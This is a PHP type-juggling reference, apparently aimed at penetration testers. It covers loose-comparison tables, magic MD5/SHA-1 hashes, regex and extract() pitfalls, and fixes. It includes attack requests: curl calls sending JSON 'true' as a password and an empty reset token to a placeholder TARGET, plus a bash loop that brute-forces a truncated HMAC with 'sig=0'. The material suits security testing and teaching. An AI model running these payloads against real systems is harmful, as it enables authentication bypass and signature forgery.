---
title: PHP type juggling — Reference
brand: Type <span>juggling</span>
tagline: PHP type juggling reference · what == really compares, on PHP 8
sub: You do not need the right value. You need a value the code takes for the right one
---
A practical reference for **loose comparisons** and the mistakes that travel with them in
PHP. Everything here was checked on PHP 8.3: where older versions behave differently, it
says so. Use only on systems you are authorized to test.

# Workflow

```
1. Which PHP is it? (X-Powered-By, error pages, behaviour of 0 == "a")
2. Find the comparison: a login, a token, a signature, a code, a hash, a price, a role.
3. Send the same field with every type you can: text, number, true, false, null, a list.
4. Send the same value spelled differently: 1e3, 1000.0, " 1000", 0e123.
5. If the comparison is strict, look around it: what feeds it, and what was done to the value before.
```

# What == does {#loose}

| Left | Right | PHP 8 | PHP 7 |
|---|---|:---:|:---:|
| `true` | `"any text"` | true | true |
| `true` | `""` · `"0"` · `0` · `[]` · `null` | false | false |
| `null` | `""` · `0` · `false` · `[]` | true | true |
| `null` | `"0"` · `"a"` | false | false |
| `0` | `"a"` | **false** | true |
| `0` | `""` | **false** | true |
| `0` | `"0"` · `"0.0"` · `"0e99"` · `" 0"` | true | true |
| `"1e3"` | `"1000"` | true | true |
| `"0e123"` | `"0e456"` | true | true |
| `"abc"` | `"ABC"` | false | false |
| `[]` | `false` · `null` | true | true |
| `"1"` | `"01"` · `"1.0"` · `"+1"` · `" 1"` · `"1 "` | true | true (not the last) |

Rules of thumb for PHP 8:

- A **boolean** on either side turns the other side into a boolean. `true` equals almost anything.
- **null** equals everything that is empty.
- Two texts that both **look like numbers** are compared as numbers.
- A number and a text that does **not** look like a number are compared as texts (this is what changed in PHP 8).

The same rules are behind `in_array()` and `array_search()` without their third argument,
`switch`, `<`, `>` and `<=>`.

Which types can you send?

| Channel | Types |
|---|---|
| a form field, a query string, a cookie | text, or an array (`x[]=1`, `x[a]=1`) |
| JSON | text, numbers, `true`, `false`, `null`, lists, objects |
| a serialized value | anything, objects included |
| XML, YAML | depends on the parser: often numbers and booleans too |

```bash
curl -s http://TARGET/login -H 'Content-Type: application/json' -d '{"user":"admin","password":true}'
curl -s http://TARGET/reset -d 'token='                    # a token that was never generated is null
```

# Magic hashes {#magic-hashes}

A hash that reads `0e` followed only by digits is the number zero for `==`. Two of them are
equal, whatever they are hashes of.

| Hash | Text | Its hash |
|---|---|---|
| md5 | `240610708` | `0e462097431906509019562988736854` |
| md5 | `QNKCDZO` | `0e830400451993494058024219903391` |
| md5 | `aabg7XSs` | `0e087386482136013740957780965295` |
| md5 | `0e215962017` | `0e291242476940776845150308577824` (equal to its own hash) |
| sha1 | `aaroZmOk` | `0e66507019969427134894567494305185566735` |
| sha1 | `aaK1STfY` | `0e76658526655756207688271159624026011393` |

Useful when a stored hash has that shape, when you can choose the stored hash (register with
a magic password, then log in with another), and when a salt is known: search for a value
whose salted hash is magic. One hash in about 300 million has the shape for MD5.

# Numbers {#numbers}

```
1000   ==   "1e3"   "1000.0"   "+1000"   " 1000"   "1000 "   "01000"   "999.99999999999999999"
```

| Function | `"1e3"` | `"12abc"` | `" 12"` | `"0x1A"` |
|---|---|---|---|---|
| `is_numeric()` | true | false | true | false |
| `(int)` · `intval()` | 1000 | 12 | 12 | 0 |
| `== 1000` / `== 12` | true | false | true | false |
| `ctype_digit()` | false | false | false | false |

A check on the characters (`str_contains`, a banned list, `ctype_digit`, a length) and a
check on the value (`==`, `<`, `intval`) can disagree. Also: `(int)` stops at
9223372036854775807 (every larger text becomes that number), and a float loses the last
digits: `"9007199254740993" == 9007199254740992.0` is true.

# Patterns {#patterns}

| The pattern | Gets through |
|---|---|
| `/^[a-z]+$/` | `"host\n"`: `$` also matches before a final newline. Use `\z`, or the `D` flag |
| `/^admin/` on a list of lines with the `m` flag | any line that starts that way |
| `preg_match()` returns `false` on an error | `if (!preg_match(…))` treats an error as "no match": invalid UTF-8 with the `u` flag, or a text long enough to hit the backtrack limit |
| a banned word, checked once | upper case, the word inside itself (`selselectect`), an encoding the check does not decode |
| `strpos($text, $word) == false` | the word at position 0 looks like "not found" |

# Variables {#variables}

```php
extract($_GET);          // ?correct=x&is_admin=1   every field becomes a variable, existing ones included
parse_str($query, $out); // safe with the second argument. Without it (PHP 7) it did the same as extract()
$$name = $value;         // a variable whose name comes from the request
foreach ($_POST as $key => $value) { $$key = $value; }
```

Look for variables that are set before these lines and used after them: flags, secrets,
expected values, file names.

# Hashes {#hashes}

| The code | The problem |
|---|---|
| `password_verify($pepper . $password, $hash)` | bcrypt reads 72 bytes: a long prefix leaves few or none for the password |
| `password_hash($password)` with a long user-controlled prefix (`$email . $password`) | the same |
| `md5($a) == md5($b)` | magic hashes |
| `md5($a) === md5($b)` with `$a !== $b` | a real collision: MD5 pairs are public (Wang and Yu, 2004; `fastcoll` makes new ones in seconds). SHA-1 has one too (SHAttered, 2017) |
| `md5($x)` / `sha1($x)` with an array | a `TypeError` on PHP 8. On PHP 7 both returned null, and `null === null` |
| `strcmp($a, $b) == 0` with an array | a `TypeError` on PHP 8. On PHP 7 it returned null, and `null == 0` |
| `md5($password, true)` inside an SQL query | raw bytes can contain `'or'`: the text `ffifdyop` is the classic |

```bash
printf 'studio8-anything' | wc -c       # count what is left of the 72 bytes after the prefix
```

# Signatures {#signatures}

```php
if (hash_hmac('sha256', $data, $key) == $_GET['sig'])          // loose
if (substr(hash_hmac('sha256', $data, $key), 0, 8) == $sig)    // loose and short
```

A full hash is magic too rarely to wait for. A short one is not: eight hexadecimal characters
read as zero about once in 4,000 (`0e` and six digits). Send `sig=0` and change something in
the signed data (an id, a timestamp, a field nobody reads) until it is accepted.

```bash
for n in $(seq 1 40000); do
  curl -s http://TARGET/ticket -d "number=$n&signature=0" | grep -q 'winning' && { echo "$n"; break; }
done
```

Also: `==` between a signature and `true` sent in JSON, and timing differences when the
comparison is not constant-time.

# Outside PHP

```
JavaScript   "0" == false   [] == ""   [1] == 1   null == undefined        use ===
MySQL        'abc' = 0 is true   '1abc' = 1 is true                        a text compared with a number is cast
Python 2     'a' > 0                                                       gone in Python 3
Perl         "abc" == 0   "1e3" == 1000
```

# Reporting and fixing

- Show the request, the comparison in the code if you have it, and the value that passed.
- `===` and `!==` everywhere. `hash_equals()` for secrets, hashes and signatures.
- `in_array($x, $list, true)`, `array_search($x, $list, true)`.
- Check the type of what arrives (`is_string`) before anything else, above all with JSON.
- `\A…\z` or the `D` flag in patterns. No `extract()` on request data.
- Hash the password alone with `password_hash()`. Pepper with an HMAC first, if at all.
